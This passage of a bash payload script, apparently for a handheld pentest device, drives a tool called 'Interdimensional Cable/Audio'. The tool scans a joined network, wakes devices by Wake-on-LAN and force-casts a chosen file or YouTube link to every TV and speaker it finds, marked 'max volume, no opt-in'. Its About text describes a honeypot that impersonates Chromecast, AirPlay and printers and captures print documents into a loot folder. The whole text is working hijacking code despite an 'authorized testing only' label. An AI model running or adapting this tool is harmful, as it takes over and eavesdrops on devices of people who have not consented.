            ALERT "Could not start the local media server.\n\n$(tail -n 6 "$SERVE_OUT" 2>/dev/null)"
            stop_media_server
            return
        fi
        LOG "green" "Serving from the pager:"
        LOG "  $URL"
    fi
    LOG ""

    # 5. push the local URL to the selected device(s)
    : > "$RUNLOG"
    LED RED
    play_start
    ok=0
    for i in "${sel[@]}"; do
        push_one "$i" 0
        rc=$?
        [ $rc -eq 0 ] && ok=$((ok + 1))
    done

    LOG ""
    LOG "green" "Pushed to $ok of ${#sel[@]} device(s). Streaming from the pager."
    while IFS= read -r line; do
        [ -n "$line" ] && LOG "  $line"
    done < "$RUNLOG"
    LOG ""
    LOG "cyan" "The pager is streaming '$MEDIA_NAME'."
    LOG "Keep it on this screen while the device plays."
    LOG "Press A to stop streaming."

    # 6. hold while the server runs; stop on button or if the server dies
    LED GREEN
    while kill -0 "$SERVE_PID" 2>/dev/null; do
        if check_for_stop; then
            LOG "yellow" "Button pressed. Stopping stream..."
            break
        fi
        sleep 1
    done

    stop_media_server
    LED GREEN
    play_done
    LOG ""
    LOG "green" "Local stream stopped."
    ALERT "Interdimensional Cable/Audio local stream stopped\n\nFile: $MEDIA_NAME\nPushed to: $ok of ${#sel[@]} device(s)\n\nFolder: $MEDIADIR"
}

# === BLAST ALL TVS ===
# One shot at every discovered TV at once, each with its best method:
#   Chromecast / DLNA / AirPlay  -> the local file streamed from the pager
#   Roku (ECP :8060, Permissive) -> a YouTube video (Roku can't take the file)
# Then a plain per-device report of what played vs. what was protected.
# Pick a YouTube link for the Roku path: choose a saved one, type a new one
# (optionally saving it), or use the default. Mirrors the media-file picker.
fire_tier() {
    # fire the given target indices in parallel, each to its own temp log
    local idx
    for idx in "$@"; do
        ( push_one "$idx" 0 > "/tmp/blastpush.$$.$idx" 2>&1 ) &
    done
}

pick_link() {
    local -a labels urls
    local line lbl u pick newu resp nm i
    mkdir -p "$(dirname "$LINKSFILE")" 2>/dev/null
    if [ -f "$LINKSFILE" ]; then
        while IFS= read -r line; do
            case "$line" in ''|'#'*) continue ;; esac
            case "$line" in
                *'|'*) lbl="${line%%|*}"; u="${line#*|}" ;;
                *) lbl="$line"; u="$line" ;;
            esac
            [ -z "$u" ] && continue
            labels+=("$lbl"); urls+=("$u")
        done < "$LINKSFILE"
    fi
    pick=$(LIST_PICKER "YouTube link for Roku" "${labels[@]}" "Type a new link" "Rick Astley (default)" "Rick Astley (default)")
    [ -z "$pick" ] && return 1
    case "$pick" in
        "Rick Astley (default)")
            YT_RAW="$YT_DEFAULT"; return 0 ;;
        "Type a new link")
            newu=$(TEXT_PICKER "Paste a YouTube link" "https://youtu.be/")
            case "$newu" in ''|'https://youtu.be/') return 1 ;; esac
            YT_RAW="$newu"
            resp=$(CONFIRMATION_DIALOG "Save this link in the pager for next time?")
            if confirmed "$resp"; then
                nm=$(TEXT_PICKER "Name for this link" "my link")
                [ -z "$nm" ] && nm="$newu"
                nm=$(printf '%s' "$nm" | tr '|' ' ')
                printf '%s|%s\n' "$nm" "$newu" >> "$LINKSFILE"
            fi
            return 0 ;;
        *)
            i=0
            while [ $i -lt ${#labels[@]} ]; do
                if [ "${labels[$i]}" = "$pick" ]; then YT_RAW="${urls[$i]}"; return 0; fi
                i=$((i + 1))
            done
            YT_RAW="$pick"; return 0 ;;
    esac
}

run_wake() {
    # Wake-on-LAN only: scan the network for devices, then power them all on.
    # Casts nothing. Self-contained - no need to run Scan or Blast first; the
    # engine's own arp-scan sweep finds the MACs as part of this step.
    local out woke live
    LED CYAN 2>/dev/null
    LOG "cyan" "Scanning $IFACE for devices,"
    LOG "cyan" "then waking them (Wake-on-LAN)..."
    LOG ""
    LOG "No media is cast - power-on only."
    LOG "This can take ~30s while it scans."
    LOG ""
    out=$(python3 "$ENGINE" wake --iface "$IFACE" 2>&1)
    woke=$(printf '%s' "$out" | grep -o 'WoL sent to [0-9]*' | grep -o '[0-9]*' | head -n1)
    live=$(printf '%s' "$out" | grep -o '([0-9]* live'     | grep -o '[0-9]*' | head -n1)
    [ -z "$woke" ] && woke=0
    [ -z "$live" ] && live=0
    LOG "green" "Found $live device(s) on the network."
    LOG "green" "Wake sent to $woke device(s)."
    LOG ""
    LOG "A device only wakes if Wake-on-LAN is"
    LOG "enabled on it (e.g. LG TV: Quick Start+"
    LOG "and Turn on via Wi-Fi)."
    LED GREEN 2>/dev/null
    WAIT_FOR_INPUT
    LED WHITE 2>/dev/null
    return 0
}

run_blast() {
    local seconds total i resp yt tag kind dip dname dverdict played

    # 1. local file for the real media renderers
    pick_media_file || return

    # 2. YouTube link for Roku: pick a saved one, type a new one, or default
    pick_link || { YT_RAW=""; return; }
    yt="$YT_RAW"
    MAXVOL=1   # directive: every discovered device, max volume, no opt-in

    # 3. discovery
    seconds=$(NUMBER_PICKER "Discovery seconds (5-60)" "20")
    case $? in
        "${DUCKYSCRIPT_CANCELLED:-__cancelled}"|"${DUCKYSCRIPT_REJECTED:-__rejected}"|"${DUCKYSCRIPT_ERROR:-__error}")
            YT_RAW=""; return ;;
    esac
    case "$seconds" in ''|*[!0-9]*) seconds=20 ;; esac
    [ "$seconds" -lt 5 ] && seconds=5
    [ "$seconds" -gt 60 ] && seconds=60

    mkdir -p "$LOOTDIR"
    # Wake sleeping (but networked) devices first, then let them boot.
    LOG "cyan" "Waking sleeping devices (Wake-on-LAN)..."
    python3 "$ENGINE" wake --iface "$IFACE" >/dev/null 2>&1
    sleep "$BLAST_WAKE_WAIT"
    LED CYAN
    if ! collect_scan "$seconds" "Finding every TV..."; then
        LED RED; play_fail
        ALERT "Discovery failed.\n\n$(head -n 3 "$SCANERR" 2>/dev/null)"
        YT_RAW=""; return
    fi
    load_scan_file "$SCANFILE"
    build_cast_targets
    total=$?
    if [ "$total" -eq 0 ]; then
        LED AMBER
        ALERT "No cast / TV devices found on this network."
        YT_RAW=""; return
    fi

    # 4. confirm
    resp=$(CONFIRMATION_DIALOG "BLAST to ALL $total device(s)?\n\nFile (Chromecast/DLNA/AirPlay):\n$MEDIA_NAME\n\nYouTube (Roku):\n$yt")
    if ! confirmed "$resp"; then YT_RAW=""; return; fi

    for i in "${CAST_KIND[@]}"; do
        if [ "$i" = "chromecast" ]; then ensure_ssl; break; fi
    done

    # 5. set the cast source: external URL (devices fetch it) or pager-served file
    LED AMBER
    LOG ""
    if [ -n "$MEDIA_IS_URL" ]; then
        URL="$MEDIA_URL"
        LOG "green" "Casting external stream URL:"
        LOG "  $URL"
    else
        LOG "cyan" "Starting local media server on $IFACE ($IFACE_IP)..."
        if ! start_media_server; then
            LED RED; play_fail
            ALERT "Could not start the local media server.\n\n$(tail -n 6 "$SERVE_OUT" 2>/dev/null)"
            stop_media_server; YT_RAW=""; return
        fi
        LOG "green" "Serving $MEDIA_NAME at:"
        LOG "  $URL"
    fi

    # 6. blast, slowest-starting devices first + a head start, so everything
    #    lands on screen at close to the same moment (Roku/DIAL buffer slowest,
    #    DLNA/AirPlay start almost instantly). Each tier fires in parallel.
    local -a slow med fast
    slow=(); med=(); fast=()
    i=0
    while [ $i -lt $total ]; do
        case "${CAST_KIND[$i]}" in
            roku|dial|kodi) slow+=("$i") ;;
            chromecast) med+=("$i") ;;
            *) fast+=("$i") ;;
        esac
        i=$((i + 1))
    done
    : > "$RUNLOG"
    LED RED; play_start
    [ ${#slow[@]} -gt 0 ] && fire_tier "${slow[@]}"
    [ ${#slow[@]} -gt 0 ] && sleep "$BLAST_LEAD_SLOW"
    [ ${#med[@]} -gt 0 ] && fire_tier "${med[@]}"
    [ ${#med[@]} -gt 0 ] && sleep "$BLAST_LEAD_MED"
    [ ${#fast[@]} -gt 0 ] && fire_tier "${fast[@]}"
    wait
    i=0
    while [ $i -lt $total ]; do
        [ -f "/tmp/blastpush.$$.$i" ] && cat "/tmp/blastpush.$$.$i" >> "$RUNLOG"
        rm -f "/tmp/blastpush.$$.$i"
        i=$((i + 1))
    done

    # 7. per-device report from the engine's VERDICT lines
    LOG ""
    LOG "green" "=== Blast results ($total device(s)) ==="
    played=0
    while IFS=$'\t' read -r tag kind dip dname dverdict; do
        [ "$tag" = "VERDICT" ] || continue
        case "$dverdict" in PLAYED*) played=$((played + 1)) ;; esac
        LOG "  [$kind] $dip $dname -> $dverdict"
    done < "$RUNLOG"
    LOG ""
    LOG "green" "$played of $total device(s) played."
    LOG ""
    LOG "cyan" "File is streaming from the pager."
    LOG "Press A to stop the file server."
    LED GREEN

    # 8. hold so the file keeps streaming until stopped
    while kill -0 "$SERVE_PID" 2>/dev/null; do
        if check_for_stop; then
            LOG "yellow" "Stopping file server..."
            break
        fi
        sleep 1
    done
    stop_media_server
    play_done
    ALERT "Interdimensional Cable/Audio blast done\n\n$played of $total device(s) played.\n\nFile: $MEDIA_NAME\nYouTube: $yt"
    YT_RAW=""
}

# === ABOUT ===
show_about() {
    LOG ""
    LOG "cyan" "Interdimensional Cable/Audio v1.2.0"
    LOG ""
    LOG "A cast and print discovery honeypot."
    LOG ""
    LOG "Honeypot impersonates:"
    LOG "  - Chromecast (_googlecast)"
    LOG "  - AirPlay / RAOP"
    LOG "  - DIAL (smart TVs, speakers)"
    LOG "  - IPP printers (print capture)"
    LOG ""
    LOG "Every probe is logged, including"
    LOG "mDNS names, SSDP user agents, HTTP"
    LOG "headers, and IPP print documents."
    LOG ""
    LOG "Castjack discovers real devices and"
    LOG "pushes one media URL to Chromecast,"
    LOG "AirPlay, DIAL or DLNA renderers."
    LOG ""
    LOG "Stream local file serves a file from"
    LOG "the pager itself, so devices play it"
    LOG "over the LAN with no internet needed."
    LOG "Put files in:"
    LOG "  $MEDIADIR"
    LOG ""
    LOG "Loot: $LOOTDIR"
    LOG ""
    LOG "red" "AUTHORIZED TESTING ONLY"
    LOG ""
    WAIT_FOR_INPUT
}

# === INTERFACE BY SCENARIO ===
# Two plain choices instead of a raw interface list.
pick_scenario_interface() {
    local pick ip name
    pick=$(LIST_PICKER "Where are the target devices?" \
        "On a network I joined (client)" \
        "Connected to the Pager's own AP" \
        "Pick interface manually")
    [ -z "$pick" ] && return 1
    case "$pick" in
        "On a network I joined"*)
            IFACE=""; IFACE_IP=""
            while IFS=$'\t' read -r name ip; do
                [ -z "$name" ] && continue
                case "$ip" in
                    172.16.52.*) ;;
                    *) IFACE="$name"; IFACE_IP="$ip"; break ;;
                esac
            done < <(python3 "$ENGINE" ifaces 2>/dev/null)
            if [ -z "$IFACE" ]; then
                ALERT "The Pager isn't joined to another network yet.\n\nJoin the target Wi-Fi in client mode first, or choose the Pager's own AP."
                return 1
            fi
            ;;
        "Connected to the Pager"*)
            IFACE="br-lan"
            IFACE_IP=$(python3 "$ENGINE" ifaces 2>/dev/null | awk -F'\t' '$1=="br-lan"{print $2; exit}')
            [ -z "$IFACE_IP" ] && IFACE_IP="172.16.52.1"
            ;;
        *)
            pick_interface || return 1
            ;;
    esac
    LOG "green" "Targets on: $IFACE ($IFACE_IP)"
    return 0
}

# === MAIN ===
LED WHITE 2>/dev/null
LOG ""
LOG "cyan" "=============================================="
LOG "cyan" "  INTERDIMENSIONAL CABLE / AUDIO"
LOG "cyan" "  one-shot cast blast to every device"
LOG "cyan" "=============================================="
LOG ""

if [ -z "$PAYLOAD_DIR" ] || [ ! -f "$ENGINE" ]; then
    LED RED 2>/dev/null
    ALERT "mirrorcast.py engine not found.\n\nExpected in /root/payloads/user/1personal/interdimensional_cable"
    exit 1
fi

if ! ensure_python; then
    LED RED 2>/dev/null
    exit 1
fi

if ! pick_scenario_interface; then
    LOG "yellow" "No target network chosen. Exiting."
    LED WHITE 2>/dev/null
    exit 1
fi

mkdir -p "$LOOTDIR"

while true; do
    LED WHITE 2>/dev/null
    mode=$(LIST_PICKER "Interdimensional Cable/Audio" \
        "Wake - power on devices, no cast" \
        "Scan - show devices, no attack" \
        "Blast - cast to every device" \
        "Exit" \
        "Wake - power on devices, no cast")
    case "$mode" in
        "Wake"*)  run_wake ;;
        "Scan"*)  run_scan ;;
        "Blast"*) run_blast ;;
        *) break ;;
    esac
done

LOG ""
LOG "green" "Interdimensional Cable/Audio exiting."
LED WHITE 2>/dev/null
exit 0
